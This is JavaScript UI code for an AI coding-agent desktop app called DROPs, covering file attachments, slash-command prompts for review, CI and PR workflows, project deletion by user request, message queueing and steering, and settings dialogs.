  const isStructuredOrBin = /\.(pdf|docx|odt|xlsx|ods|pptx|odp|epub|zip|jar|whl|vsix|asar|tgz|tar\.gz)$/i.test(file.name) || file.type === 'application/pdf';
  if (!isStructuredOrBin && fullPath && proj) {
    const nf = norm(fullPath), np = norm(proj);
    const sameCase = nf.startsWith(np + '/') || (nf.toLowerCase().startsWith(np.toLowerCase() + '/'));
    if (sameCase && /^[\w./-]+\.\w+$/.test(nf.slice(np.length + 1))) {
      const rel = nf.slice(np.length + 1);
      const t = $('#input');
      if (t) {
        const prefix = t.value && !/\s$/.test(t.value) ? ' ' : '';
        t.value = `${t.value}${prefix}@${rel} `;
        t.dispatchEvent(new Event('input'));
        updateComposer();
        toast(`Added @${rel} to context`);
        return;
      }
    }
  }
  const limit = 10 * 1024 * 1024;
  if (file.size > limit) { toast(`${file.name} is larger than 10 MB`); return; }
  let text;
  try {
    if (isStructuredOrBin) {
      const bytes = new Uint8Array(await file.arrayBuffer());
      text = typeof api.readChatFile === 'function' ? await api.readChatFile(bytes, file.name) : await api.readChatPdf(bytes, file.name);
    } else {
      text = await file.text();
      if (text.includes('\0') && typeof api.readChatFile === 'function') {
        text = await api.readChatFile(new Uint8Array(await file.arrayBuffer()), file.name);
      }
    }
  }
  catch (error) { toast(`Could not read ${file.name}: ${error.message}`); return; }
  if (draft !== composerDraftKey) { toast('Attachment was not added because the conversation changed.'); return; }
  if (text == null || text.includes('\0')) { toast(`Cannot attach binary file ${file.name}`); return; }
  const t = $('#input');
  if (t) {
    const sep = t.value && !/\n$/.test(t.value) ? '\n\n' : '';
    if (t.value.length + text.length > 128 * 1024) { toast('This attachment would exceed the 128 KB composer limit.'); return; }
    const fence = '\`'.repeat(Math.max(3, ...(text.match(/\`+/g) || []).map((run) => run.length + 1)));
    t.value = `${t.value}${sep}Attached file: ${file.name.replace(/[\r\n]/g, ' ')}\n${fence}\n${text}\n${fence}\n`;
    t.dispatchEvent(new Event('input'));
    updateComposer();
  }
}
async function addImageFile(file) {
  if (!/^image\/(png|jpeg|gif|webp)$/.test(file.type)) { toast('Only PNG, JPEG, GIF or WebP images'); return; }
  if (file.size > 5 * 1024 * 1024) { toast('Image is larger than 5 MB'); return; }
  const draft = composerDraftKey;
  const data = await new Promise((r) => { const fr = new FileReader(); fr.onload = () => r(String(fr.result).split(',')[1]); fr.onerror = fr.onabort = () => r(''); fr.readAsDataURL(file); });
  if (!data || draft !== composerDraftKey) { toast('Unable to attach this image to the current conversation.'); return; }
  S.attachments.push({ type: 'image', source: { type: 'base64', media_type: file.type, data } });
  renderAttachments();
}
function renderAttachments() {
  const box = $('#attachments');
  box.innerHTML = '';
  box.hidden = !S.attachments.length;
  S.attachments.forEach((a, i) => {
    const d = h('div', 'att'); const img = h('img'); img.src = `data:${a.source.media_type};base64,${a.source.data}`;
    const x = h('button', 'x'); x.innerHTML = icon('x', 'xs'); x.onclick = () => { S.attachments.splice(i, 1); renderAttachments(); updateComposer(); };
    d.append(img, x); box.appendChild(d);
  });
  updateComposer();
}

const SLASH = [
  { k: '/init', d: 'Analyze the project and write DROPs.md', run: () => sendText('Analyze this project thoroughly (structure, stack, build/test/lint commands, conventions, architecture, gotchas) and create or update DROPs.md in the project root with a concise, high-signal guide for future AI sessions. Use sub-agents to explore in parallel if the project is large.') },
  { k: '/review', d: 'Review uncommitted changes for bugs', run: () => sendText('Review the current uncommitted changes (use `git diff` and read the touched files). Look for bugs, edge cases, security issues, performance problems and missing tests. Report findings ranked by severity with file:line references. Do not modify files.') },
  { k: '/test', d: 'Run the tests and fix failures', run: () => sendText('Run the project\'s test suite (find the right command first). If anything fails, diagnose the root cause and fix it, then re-run until green. Report what you changed.') },
  { k: '/fix', d: 'Build/type-check and fix all errors', run: () => sendText('Run the project\'s build and type-checker/linter, then fix every error and warning you find. Re-run until clean. Report what you changed.') },
  { k: '/explain', d: 'Explain how this codebase works', run: () => sendText('Explain how this codebase works: architecture, main modules and how they interact, data flow, entry points and where to start reading. Use sub-agents to explore in parallel. No changes.') },
  { k: '/plan', d: 'Inspect the project and prepare a plan', run: () => { setMode('plan'); persistOpts(); toast('Plan mode: read-only until you approve'); } },
  { k: '/wiki', d: 'Generate Codebase Architecture Wiki (.drops/wiki/ARCHITECTURE.md)', run: async () => {
    if (!S.project || !api?.wikiGenerate) return;
    const mode = currentOpts().mode;
    const v = currentView();
    if (mode === 'plan' || mode === 'review' || (mode === 'spec' && !v?.data?.specApproved)) {
      toast('Switch out of Plan/Review/Spec mode before generating the wiki.');
      return;
    }
    toast('Generating Codebase Wiki…');
    try {
      const r = await api.wikiGenerate(S.project);
      if (r?.path) {
        toast(`Generated ${r.path} (${r.filesScanned} files)`);
        Editor.openFile(r.path, 0, { preview: true });
      }
    } catch (e) { toast(`Wiki failed: ${e.message || e}`); }
  } },
  { k: '/verify', d: 'Run automated build verification (lint/typecheck/test/build)', run: async () => {
    if (!S.project || !api?.verifyBuild) return;
    const mode = currentOpts().mode;
    const v = currentView();
    if (mode === 'plan' || mode === 'review' || (mode === 'spec' && !v?.data?.specApproved)) {
      toast('Switch out of Plan/Review/Spec mode before running build verification.');
      return;
    }
    if (mode === 'sandbox' || mode === 'auto-review') {
      sendText('Run the project build verification inside the selected Docker sandbox and report the results.');
      return;
    }
    if (mode === 'ask' && !(await confirmBox('Run build verification?', 'This will execute the project’s lint, typecheck, test, or build scripts.', 'Run'))) return;
    toast('Running build verification…');
    try {
      const r = await api.verifyBuild(S.project, { runs: 1 });
      const passed = (r.stages || []).filter((s) => s.failed === 0).length;
      toast(r.ok ? `All ${passed} verification stages passed` : `Verification failed (${passed}/${(r.stages || []).length} passed)`);
    } catch (e) { toast(`Verify failed: ${e.message || e}`); }
  } },
  { k: '/predict', d: 'Show predictive next-step suggestion', run: async () => {
    const v = currentView();
    if (!S.project || !v || !api?.predictSuggest) return;
    const preds = await api.predictSuggest(S.project, { sessionId: v.id, editedFiles: Object.keys(v.data?.changes || {}), plan: v.data?.plan || null });
    if (preds?.[0]) renderGhostPrediction(v, preds[0]);
    else toast('No high-confidence next-step prediction right now.');
  } },
  { k: '/heal', d: 'Run Self-Healing chaos drills & view health metrics', run: async () => {
    if (!S.project || !api?.healRunDrills) return;
    toast('Running Self-Healing incident drills…');
    try {
      const r = await api.healRunDrills(S.project);
      toast(`Self-Healing Drills: ${r.passed}/${r.total} passed (${r.accuracy}%)`);
    } catch (e) { toast(`Heal drills failed: ${e.message || e}`); }
  } },
  { k: '/compact', d: 'Summarize the conversation to free context', run: () => compactNow() },
  { k: '/pr', d: 'Open a pull request for this work', run: () => sendText('First check the GitHub CLI: run `gh --version` and `gh auth status`. If gh is missing, stop and tell me to install it (winget install GitHub.cli) and sign in (gh auth login) myself; never ask for or type a token. Then: if I am on the default branch, create a new branch named after the change. Commit the work with a clear message, push the branch, and open a pull request with gh pr create (a short title, and a body that says what changed, why, and how it was verified). Then run gh pr checks and report the PR link and the state of each check. Do not merge.') },
  { k: '/ci', d: 'Read failing CI checks and fix them', run: () => sendText('First check the GitHub CLI: run `gh --version` and `gh auth status`. If gh is missing, stop and tell me to install it (winget install GitHub.cli) and sign in (gh auth login) myself; never ask for or type a token. Then run gh pr checks for this branch. For each failing check, read its log (gh run view <run-id> --log-failed), find the real cause, fix it here, verify locally with the same command, commit and push. Repeat until the checks pass or the failure is clearly not caused by this change; report what you fixed and what is left.') },
  { k: '/ship', d: 'Review, resolve conflicts, fix CI, and ready PR to ship', run: () => sendText('Run the full DROPs Ship workflow using the deterministic `ship_check` tool:\n1. Call `ship_check` first to inspect git conflicts, security/policy rules (`.drops/ship-policy.json`), and open GitHub PR/CI status.\n2. Sync with the base branch (`git fetch origin`); if on the default branch, create a feature branch. Resolve any merge conflicts or conflict markers cleanly.\n3. Fix every blocker and address policy warnings (add/update tests if source changed without tests, fix any security findings), then run lint, typecheck, build, and tests locally.\n4. Commit and push the branch, create or update the PR (`gh pr create` / `gh pr view`; if `gh` is missing or unauthenticated, tell me how to sign in without asking for a token), and inspect `gh pr checks`. For any failing CI check, read `gh run view <run-id> --log-failed`, fix the root cause locally, re-verify, commit, and push until CI passes.\n5. Run `ship_check` one final time. If `Auto-Approve: YES` in `ship_check`, approve the PR (`gh pr review --approve`). Report the PR link, CI status, and deterministic `ship_check` verdict. Do not merge unless I explicitly asked to merge.') },
  { k: '/commit', d: 'Write a commit message and commit', run: () => { Panels.showSide('scm'); Panels.generateCommitMessage(); } },
  { k: '/new', d: 'Start a new session', run: () => newSession() },
  { k: '/trash-project', d: 'Choose how to remove the open project folder', run: (args) => {
    if (args) return toast('Open the project you want to remove, then use /trash-project without a path.');
    return trashCurrentProject();
  } },
  { k: '/export', d: 'Export this conversation to Markdown', run: () => exportSession('md') },
  { k: '/report', d: 'Export an HTML review report to share', run: () => exportSession('html') },
  { k: '/share', d: 'Export a shareable session file', run: () => exportSession('json') },
  { k: '/worktree', d: 'New parallel session in its own git worktree', run: () => newWorktreeSession() },
  { k: '/mcp', d: 'Manage MCP servers', run: () => Panels.openSettings('tools') },
];
// Built-in commands plus custom ones from .drops/commands/*.md (project) and the user's commands folder.
function allSlash() {
  const builtin = new Set(SLASH.map((c) => c.k));
  const custom = (S.customCommands || []).filter((c) => !builtin.has('/' + c.name)).map((c) => ({
    k: '/' + c.name, d: c.description + (c.source === 'project' ? ' · project' : ' · yours'), needsArgs: c.prompt.includes('$ARGUMENTS'),
    run: (args) => sendText(c.prompt.replace(/\$ARGUMENTS/g, args || '').trim()),
  }));
  return [...SLASH, ...custom];
}
async function loadCustomCommands() { try { S.customCommands = await api.listCommands(S.project); } catch { S.customCommands = []; } }
function sendText(text) { $('#input').value = text; send(); }

function requestsProjectTrash(text) {
  const request = String(text).trim().replace(/[.!।]+$/, '').replace(/\s+/g, ' ');
  return /^(?:please )?(?:(?:permanently delete|delete|trash) (?:this|the current|the open|the whole|the entire) (?:project|workspace)(?: folder)?(?: permanently)?|move (?:this|the current|the open) (?:project|workspace)(?: folder)? to (?:the )?(?:recycle bin|trash))(?: please)?$/i.test(request) ||
    /^(?:ei|current) project(?: folder)?(?: ta)? (?:(?:permanently )?delete koro|(?:permanently )?delete kore dao|recycle bin e dao)$/i.test(request) ||
    /^(?:এই|বর্তমান) প্রজেক্ট(?: ফোল্ডার)?(?:টা|টি)? (?:(?:স্থায়ীভাবে |স্থায়ীভাবে )?মুছে দাও|ডিলিট করো|রিসাইকেল বিনে পাঠাও)$/.test(request);
}

function isRemovalFollowUp(text) {
  const request = text.trim().replace(/[.!।]+$/, '').replace(/\s+/g, ' ');
  return /^(?:now delete|delete now|delete it(?: now)?|delete|trash it|(?:ekhon|ebar) delete koro|(?:এখন|এবার) (?:মুছে দাও|ডিলিট করো))$/i.test(request);
}

function lastRemovalRequest(view) {
  if (!view || view.data.projectDir !== S.project) return '';
  if (view.lastComposerRequest !== undefined) return view.lastComposerRequest;
  const turns = view.data.turns || [];
  const lastInline = view.data.inlineExchanges?.at(-1);
  return lastInline?.turnIndex === turns.length - 1 ? lastInline.prompt : turns.at(-1)?.text || '';
}

async function askWhatToDelete(view, text) {
  const project = S.project;
  if (!project) { toast('Open a project folder first.'); return; }
  if (!view || view.data.projectDir !== project) {
    try { await newSession(); }
    catch (error) { toast(error.message || 'Could not open a conversation.'); return; }
    view = currentView();
    if (S.project !== project || view?.data.projectDir !== project) return;
  }
  const bn = S.settings.uiLanguage === 'bn';
  const say = (en, bangla) => bn ? bangla : en;
  $('#hero').hidden = true;
  view.el.hidden = false;
  document.body.classList.remove('is-home');
  appendUser(view, text);

  const input = $('#input');
  const card = h('div', 'remove-target-card');
  card.setAttribute('role', 'group');
  const title = say('What do you want to delete?', 'কী মুছে ফেলতে চান?');
  card.setAttribute('aria-label', title);
  card.appendChild(h('h3', 'remove-target-title', title));
  function choice(label, description, glyph, select) {
    const button = h('button', 'remove-target-option');
    button.type = 'button';
    const leading = h('span', 'remove-target-icon');
    leading.innerHTML = icon(glyph, 'sm');
    const copy = h('span', 'remove-target-copy');
    copy.append(h('span', 'remove-target-label', label), h('span', 'remove-target-detail', description));
    const arrow = h('span', 'remove-target-arrow');
    arrow.innerHTML = icon('chevronRight', 'xs');
    button.append(leading, copy, arrow);
    button.onclick = () => {
      if (S.project === project && currentView() === view) select();
    };
    return button;
  }
  card.append(
    choice(say('Specific files', 'নির্দিষ্ট ফাইল'), say('Enter the file names', 'ফাইলের নাম লিখুন'), 'file', () => {
      card.remove();
      if (!input.value.trim()) input.value = 'Delete ';
      input.focus();
      input.setSelectionRange(input.value.length, input.value.length);
      autosize();
      updateComposer();
    }),
    choice(say('Entire project folder', 'পুরো প্রজেক্ট ফোল্ডার'), baseName(project), 'folder', () => {
      view.lastComposerRequest = 'Delete this project folder';
      trashCurrentProject();
    }),
  );
  view.removalQuestion?.remove();
  view.removalQuestion = card;
  place(view, card);
  input.value = '';
  autosize();
  updateComposer();
}

let projectTrashPending = false;
async function trashCurrentProject() {
  const root = S.project;
  if (!root) { toast('Open a project folder first.'); return; }
  if (projectTrashPending) return;
  if (currentView()?.busy) { toast('Stop the current task before removing the project folder.'); return; }
  projectTrashPending = true;
  try {
    const result = await api.trashProject(root);
    if (result?.cancelled) return;
    if (!result?.ok) throw new Error(result?.error || 'Could not remove this project folder.');
    if (S.project === root) {
      Editor.closeAll?.(true);
      S.project = null; S.current = null; S.split = null;
      S.git = null; S.bit = null; S.bitPending = null;
      $('#input').value = ''; S.attachments = [];
      $('#projectName').textContent = 'No project';
      $('#projectBtn').title = 'Switch project (Ctrl+O)';
      S.settings = await api.getSettings().catch(() => S.settings);
      showCurrent();
      await Panels.loadTree();
    }
    toast(result.permanent ? `${baseName(root)} permanently deleted.` : `${baseName(root)} moved to the Recycle Bin.`);
  } catch (error) { toast(error.message); }
  finally { projectTrashPending = false; }
}

async function send(action = 'inline') {
  if (typeof action !== 'string') action = 'inline';
  const t = $('#input');
  const text = t.value.trim();
  if (!text && !S.attachments.length) return;
  if (typeof closePop === 'function') closePop();
  const view = currentView();
  const previous = lastRemovalRequest(view);
  const followUp = !S.attachments.length && action === 'inline' && isRemovalFollowUp(text);
  const removeProject = !S.attachments.length && (text === '/trash-project' ||
    (action === 'inline' && (requestsProjectTrash(text) || (followUp && requestsProjectTrash(previous)))));
  if (view && view.data.projectDir === S.project) view.lastComposerRequest = removeProject ? 'Delete this project folder' : text;
  if (!removeProject && !followUp) view?.removalQuestion?.remove();
  if (removeProject) return trashCurrentProject();
  if (followUp) return askWhatToDelete(view, text);
  const selModel = $('#modelSel').value || '';
  const isLocal = /^(ollama|lmstudio):/.test(selModel) || (selModel === 'auto' && (S.settings.ollamaEnabled || S.settings.lmstudioEnabled));
  if (!S.settings.hasKey && !isLocal) { toast('Add an API key in Settings before sending a message.'); Panels.openSettings('providers'); return; }
  if (!S.project) { await pickProject(); if (!S.project) return; }
  const word = text.split(/\s/)[0];
  const cmd = word.startsWith('/') ? allSlash().find((c) => c.k === word) : null;
  if (cmd) { if (S.attachments.length) { S.attachments.splice(0); renderAttachments(); } t.value = ''; autosize(); updateComposer(); cmd.run(text.slice(word.length).trim()); return; }
  let v = currentView();
  const images = S.attachments.splice(0);
  t.value = '';
  if (!v) {
    try { await newSession(); v = currentView(); }
    catch (error) { toast(error.message || 'Could not start a new conversation.'); }
    if (!v) { t.value = text; S.attachments.push(...images); renderAttachments(); autosize(); updateComposer(); return; }
  }
  renderAttachments();
  t.value = ''; autosize();
  doSend(v, text || 'See the attached image.', images, action);
}

async function sendInlineReply(v, text, images) {
  const replyId = `inl_${crypto.randomUUID()}`;
  appendUser(v, text, null, images);
  const entry = createInlineReply(text, images);
  entry.wrap.dataset.inlineId = replyId;
  (v.inlineReplies ||= new Map()).set(replyId, entry);
  place(v, entry.wrap);
  autoScroll(v);
  updateComposer();
  const opts = v.id === S.current ? currentOpts() : { model: v.data.model, effort: v.data.effort, mode: v.data.mode };
  let error;
  try {
    const result = await api.send(v.id, text, opts, images, { action: 'inline', replyId });
    if (result?.replyId !== replyId) error = result?.error || 'DROPs could not start this reply.';
  } catch (err) {
    error = err?.message || 'DROPs could not start this reply.';
  }
  if (error && v.inlineReplies.delete(replyId)) showInlineReplyError(v, entry, error, entry.text);
}

async function doSend(v, text, images, action = 'inline') {
  if (typeof action !== 'string') action = 'inline';
  $('#hero').hidden = true; v.el.hidden = S.current !== v.id;
  if (v.id === S.current) {
    document.body.classList.remove('is-home');
    Panels.renderStageHeader?.(S.activeStageTab || 'browser');
  }
  renderMissionBar(v);
  const isRunning = v.busy;
  const automaticAction = isRunning && action === 'inline' ? window.MidRunIntent.midRunAction(text) : action;
  const quiet = automaticAction !== action;
  action = automaticAction;
  const isInline = isRunning && action === 'inline';
  const isSplit = isRunning && action === 'split';
  if (!isRunning) { S.userInspLock = false; v._autoOpenedBrowser = false; }
  if (isInline) return sendInlineReply(v, text, images);
  const opts = v.id === S.current ? currentOpts() : { model: v.data.model, effort: v.data.effort, mode: v.data.mode };
  if (isSplit) {
    const r = await api.send(v.id, text, opts, images, { action: 'split' });
    if (r?.split) {
      const fgId = r.foregroundSession?.id || v.id;
      const bgId = r.backgroundSessionId;
      v.id = bgId;
      v.data = r.backgroundSession;
      v.busy = true;
      v.el.hidden = true;
      S.views.delete(fgId);
      S.views.set(bgId, v);

      const fgView = makeView(r.foregroundSession);
      fgView.el.hidden = false;
      fgView.busy = true;
      fgView.started = Date.now();
      S.current = fgView.id;
      Object.assign(fgView.data, opts);
      fgView.data.messages.push({ role: 'user', content: text });
      const u = appendUser(fgView, text, null, images);
      u.classList.add('pending');
      setWorking(fgView, true, 'Thinking');
      syncChatScroll(fgView);
      updateComposer();
      toast('Previous task moved to background — answering your message now');
      Panels.renderSessions?.();
      Panels.renderTasks?.();
      return;
    }
    if (r?.error) {
      onEvent({ sessionId: v.id, type: 'error', message: r.error });
    }
    return;
  }
  let tagText = null;
  if (isRunning && !quiet) {
    tagText = action === 'steer' ? 'Waiting for the next agent step' : 'Queued — runs after current task';
  }
  const u = appendUser(v, text, null, images, tagText);
  if (isRunning && action === 'steer') {
    const tag = u.querySelector('.tag');
    tag?.classList.add('steer');
    tag?.setAttribute('role', 'status');
  }
  if (!isRunning) u.classList.add('pending');
  // Say once per session how DROPs works with a small local model: it keeps it to a plan and checks its work, and
  // the reply says plainly what was not done or checked. (DROPs exists to make small models do good work, so it
  // does not tell the user to switch to a bigger one.)
  const pickedModel = v.id === S.current ? $('#modelSel').value : v.data.model;
  const mi = S.info?.models.find((x) => x.id === pickedModel);
  if (!isRunning && !v.smallWarned && mi?.params && mi.params < 14 && !mi.cloud) {
    v.smallWarned = true;
    place(v, noticeEl('info', `${mi.label.split(' — ')[0]} is a small local model. DROPs keeps it to a plan, checks each change, and says plainly in the reply what was not done or not checked. Big jobs go best as a few smaller asks.`));
  }
  autoScroll(v);
  if (!isRunning) { v.busy = true; v.started = Date.now(); setWorking(v, true, 'Thinking'); }
  updateComposer();
  Object.assign(v.data, opts);
  const message = { role: 'user', content: text };
  if (!isRunning) v.data.messages.push(message);
  const r = await api.send(v.id, text, opts, images, { action: isRunning ? action : 'queue', quiet })
    .catch((err) => ({ error: err?.message || 'DROPs could not send the message.' }));
  if (r?.queued) {
    if (r.task?.task_id) {
      u.dataset.task = r.task.task_id;
      // Like Claude Code: a queued message can still be sent now, to the running agent.
      const now = h('button', 'btn ghost sm send-now'); now.innerHTML = icon('arrowUp', 'xs') + 'Send now';
      now.onclick = async () => { now.disabled = true; const x = await api.taskRunNow(r.task.task_id); if (x?.error) { toast(x.error); now.disabled = false; } else now.remove(); };
      if (!quiet) u.appendChild(now);
    }
    if (!quiet) toast(`Message queued (#${r.position})`);
    Panels.renderTasks?.();
  } else if (r?.steered) {
    if (r.task?.task_id) {
      u.dataset.task = r.task.task_id;
      const status = v.earlySteerStatus?.get(r.task.task_id);
      const tag = u.querySelector('.tag.steer');
      if (status && tag) applySteerStatus(tag, status);
      v.earlySteerStatus?.delete(r.task.task_id);
    }
    Panels.renderTasks?.();
  } else if (r?.error) {
    const tag = u.querySelector('.tag') || u.appendChild(h('span', 'tag'));
    tag.classList.remove('steer');
    tag.setAttribute('role', 'status');
    tag.textContent = 'Message failed to send';
    tag.title = r.error;
    const restore = h('button', 'ui-text-btn', 'Restore draft'); restore.type = 'button';
    restore.onclick = () => restoreComposerPrompt(v, { text, images });
    u.appendChild(restore);
    if (!isRunning && u.classList.contains('pending')) {
      u.classList.remove('pending');
      const index = v.data.messages.indexOf(message);
      if (index >= 0) v.data.messages.splice(index, 1);
      v.busy = false;
      setWorking(v, false);
      updateComposer();
    }
    if (v.id === S.current) toast(r.error);
  }
}

async function rewind(v, turnIndex) {
  if (v.busy) { toast('Stop the agent first (Esc)'); return; }
  const t = v.data.turns[turnIndex];
  const files = t ? v.data.turns.slice(turnIndex).reduce((n, x) => n + Object.keys(x.files || {}).length, 0) : 0;
  if (!(await confirmBox('Rewind to this message?', `Everything after this message is removed${files ? ` and ${files} file change${files > 1 ? 's' : ''} made since then ${files > 1 ? 'are' : 'is'} restored` : ''}. Your message goes back into the input box so you can edit and resend it.`, 'Rewind'))) return;
  const r = await api.rewind(v.id, turnIndex);
  if (r.error) { toast(r.error); return; }
  v.data = r.session;
  restoreToolActivity(v);
  renderHistory(v);
  showCurrent();
  Editor.reloadAll?.();
  $('#input').value = r.text; autosize(); updateComposer(); $('#input').focus();
  toast((r.restored ? `Rewound · ${r.restored} file${r.restored > 1 ? 's' : ''} restored` : 'Rewound') + (r.kept?.length ? ` · kept your own changes to ${r.kept.join(', ')}` : ''));
  Panels.refreshGitSoon();
}
async function retryTurn(v, turnIndex) {
  return resendPrompt(v, v.turnPrompts?.get(turnIndex));
}
async function forkSession(v) {
  const r = await api.forkSession(v.id);
  if (r?.error) { toast(r.error); return; }
  await openSession(r.id);
  Panels.renderSessions();
  toast('Forked: a new session with this conversation');
}
async function compactNow() {
  const v = currentView();
  if (!v || v.busy) { toast(v ? 'Wait for the agent to finish' : 'No session'); return; }
  setWorking(v, true, 'Compacting context');
  const r = await api.compact(v.id, currentOpts());
  setWorking(v, false);
  if (r.error) { toast(r.error); return; }
  v.data = r.session;
  restoreToolActivity(v);
  renderHistory(v);
  showCurrent();
  toast('Context compacted');
}
async function exportSession(format = 'md') {
  const v = currentView(); if (!v) { toast('Open a session first'); return; }
  try {
    const p = await api.exportSession(v.id, format);
    if (p) toast('Exported to ' + baseName(p));
    else toast('Export cancelled');
  } catch (e) {
    toast(`Export failed: ${e?.message || e}`);
  }
}
async function importSession() {
  const r = await api.importSession();
  if (!r) return;
  if (r.error) { toast(r.error); return; }
  await Panels.renderSessions();
  await openSession(r.id);
  toast('Shared session imported (read-only history; you can continue it)');
}
async function newWorktreeSession() {
  if (!S.project) { toast('Open a git project first'); return; }
  if (!S.git?.isRepo) { toast('Worktrees need a git repository — initialize one in Source control'); return; }
  const label = await promptText('New parallel session', 'Short name for the branch (e.g. add-login)');
  if (!label) return;
  const o = currentOpts();
  const data = await api.newSession(S.project, { model: usableModel(o.model || S.settings.defaultModel), effort: o.effort, mode: o.mode, worktree: true, worktreeLabel: label });
  if (data.error) { toast(data.error); return; }
  const v = makeView(data);
  S.current = v.id;
  await setProject(data.projectDir, true);
  S.current = v.id;
  showCurrent();
  toast(`Working in ${data.worktree.branch} — other sessions keep running on their own branches`);
}
function promptText(title, placeholder, initialValue = '', okLabel = 'Create', multiline = false) {
  return new Promise((res) => {
    const o = h('div', 'overlay center');
    const m = h('div', 'modal'); m.style.width = 'min(440px, 92vw)';
    m.setAttribute('role', 'dialog'); m.setAttribute('aria-modal', 'true');
    m.innerHTML = `<div class="modal-head"><h2>${esc(title)}</h2><button type="button" class="icon-btn modal-close" title="Close">${icon('x', 'xs')}</button></div><div class="modal-body" style="padding-top:14px"><input class="input" style="width:100%"></div>`;
    const f = h('div', 'modal-foot'); const no = h('button', 'btn', 'Cancel'); const yes = h('button', 'btn primary', okLabel);
    f.append(no, yes); m.appendChild(f); o.appendChild(m); document.body.appendChild(o);
    const release = trapFocus(m);
    const original = $('input', m);
    const inp = multiline ? h('textarea', 'input') : original;
    if (multiline) { inp.rows = 6; inp.style.width = '100%'; original.replaceWith(inp); }
    inp.placeholder = placeholder || ''; inp.value = initialValue || ''; inp.setAttribute('aria-label', title); if (initialValue) inp.select(); inp.focus();
    const done = (r) => { document.removeEventListener('keydown', onEsc, true); release(); o.remove(); res(r); };
    const onEsc = (e) => { if (e.key === 'Escape') { e.preventDefault(); e.stopPropagation(); done(null); } };
    document.addEventListener('keydown', onEsc, true);
    no.onclick = () => done(null); $('.modal-close', m).onclick = () => done(null);
    yes.onclick = () => done(inp.value.trim() || null);
    o.onclick = (e) => { if (e.target === o) done(null); };
    inp.onkeydown = (e) => { if (!multiline && !e.isComposing && e.key === 'Enter') done(inp.value.trim() || null); };
  });
}
window.promptText = promptText;

// ---------- dialogs ----------
/** Lessons learned: what DROPs remembers from past mistakes. Pending ones are not used until confirmed. */
async function lessonsBox() {
  const o = h('div', 'overlay center');
  const m = h('div', 'modal'); m.style.width = 'min(620px, 94vw)';
  m.setAttribute('role', 'dialog'); m.setAttribute('aria-modal', 'true');
  m.innerHTML = `<div class="modal-head"><h2>Lessons learned</h2><button type="button" class="icon-btn modal-close" title="Close">${icon('x', 'xs')}</button></div><div class="modal-body lessons-body"></div>`;
  const body = $('.lessons-body', m);
  const paint = (list) => {
    body.innerHTML = '';
    body.appendChild(h('p', 'muted', 'DROPs remembers these rules from its past mistakes and applies them in every project. Add your own permanent rule below or remove any rule that is wrong.'));
    const addRow = h('div', 'lesson-add');
    addRow.innerHTML = `<input class="input" placeholder="Add a rule (e.g. Always use pnpm instead of npm in monorepos)…"><button type="button" class="btn sm primary">Add rule</button>`;
    const addInp = $('input', addRow), addBtn = $('button', addRow);
    const submitAdd = async () => {
      const txt = addInp.value.trim();
      if (!txt) return;
      const r = await api.lessonsAdd?.(txt);
      if (r?.error) { toast(r.error); return; }
      addInp.value = '';
      paint(r?.list || await api.lessonsList());
      toast('Lesson added');
    };
    addBtn.onclick = submitAdd;
    addInp.onkeydown = (e) => { if (e.key === 'Enter') { e.preventDefault(); submitAdd(); } };
    body.appendChild(addRow);
    if (!list.length) { body.appendChild(h('div', 'empty', 'No lessons yet.')); return; }
    for (const l of list) {
      const r = h('div', 'lesson-row');
      r.innerHTML = `<span class="chip-st ${l.active ? 'on' : ''}"></span><span class="lt"></span><span class="lm"></span><button class="icon-btn" title="Remove">${icon('trash', 'xs')}</button>`;
      $('.chip-st', r).textContent = l.active ? 'Active' : 'Pending';
      $('.lt', r).textContent = l.text;
      $('.lm', r).textContent = `${l.source === 'agent' ? 'active rule' : 'noticed automatically'} · seen ${l.count || 1}×`;
      $('button', r).onclick = async () => paint(await api.lessonsRemove(l.text));
      body.appendChild(r);
    }
  };
  paint(await api.lessonsList());
  const f = h('div', 'modal-foot'); const close = h('button', 'btn primary', 'Done'); f.appendChild(close); m.appendChild(f);
  o.appendChild(m); document.body.appendChild(o);
  const release = trapFocus(m);
  const done = () => { document.removeEventListener('keydown', onEsc, true); release(); o.remove(); };
  const onEsc = (e) => { if (e.key === 'Escape') { e.preventDefault(); e.stopPropagation(); done(); } };
  document.addEventListener('keydown', onEsc, true);
  close.onclick = done; $('.modal-close', m).onclick = done; o.onclick = (e) => { if (e.target === o) done(); };
  close.focus();
}

/** Dream Mode: the last Morning Brief for this project, and a button to run a cycle now. */
async function dreamBox() {
  if (!S.project) { toast('Open a project first.'); return; }
  const project = S.project;
  const o = h('div', 'overlay center');
  const m = h('div', 'modal'); m.style.width = 'min(620px, 94vw)';
  m.setAttribute('role', 'dialog'); m.setAttribute('aria-modal', 'true'); m.setAttribute('aria-label', 'Dream Mode');
  m.innerHTML = `<div class="modal-head"><h2>Dream Mode</h2><button type="button" class="icon-btn modal-close" title="Close">${icon('x', 'xs')}</button></div><div class="modal-body dream-body"></div>`;
  const body = $('.dream-body', m);
  const paint = (brief, note = '') => {
    body.replaceChildren();
    body.appendChild(h('p', 'muted', 'While DROPs is open and idle, Dream checks this project about every six hours on a copy: it reruns a flaky-test command, tries a mutation probe, and reviews lessons. It never changes your files.'));
    if (note) body.appendChild(h('p', 'dream-note', note));
    if (!brief) { body.appendChild(h('div', 'empty', 'No Morning Brief yet for this project.')); return; }
    body.appendChild(h('p', 'muted', `Last brief: ${new Date(brief.ts).toLocaleString()}`));
    const ul = h('ul', 'dream-summary');
    for (const line of String(brief.summary || '').split(' | ').filter(Boolean)) ul.appendChild(h('li', '', line));
    body.appendChild(ul);
  };
  paint(await api.dreamBrief(project).catch(() => null));
  const f = h('div', 'modal-foot');
  const run = h('button', 'btn', 'Run now'); run.type = 'button';
  const close = h('button', 'btn primary', 'Done'); close.type = 'button';
  f.append(run, close); m.appendChild(f);
  o.appendChild(m); document.body.appendChild(o);
  const release = trapFocus(m);
  const done = () => { document.removeEventListener('keydown', onEsc, true); release(); o.remove(); };
  const onEsc = (e) => { if (e.key === 'Escape') { e.preventDefault(); e.stopPropagation(); done(); } };
  document.addEventListener('keydown', onEsc, true);
  run.onclick = async () => {
    run.disabled = true; run.textContent = 'Running…';
    try {
      const r = await api.dreamRun(project);
      paint(r?.skipped ? await api.dreamBrief(project) : r, r?.skipped ? `Skipped: ${r.reason}.` : 'Cycle finished.');
    } catch (e) { paint(await api.dreamBrief(project).catch(() => null), `Dream failed: ${e.message}`); }
    run.disabled = false; run.textContent = 'Run now';
  };
  close.onclick = done; $('.modal-close', m).onclick = done; o.onclick = (e) => { if (e.target === o) done(); };
  close.focus();
}

function confirmBox(title, text, okLabel = 'Continue') {
  return new Promise((res) => {
    const o = h('div', 'overlay center');
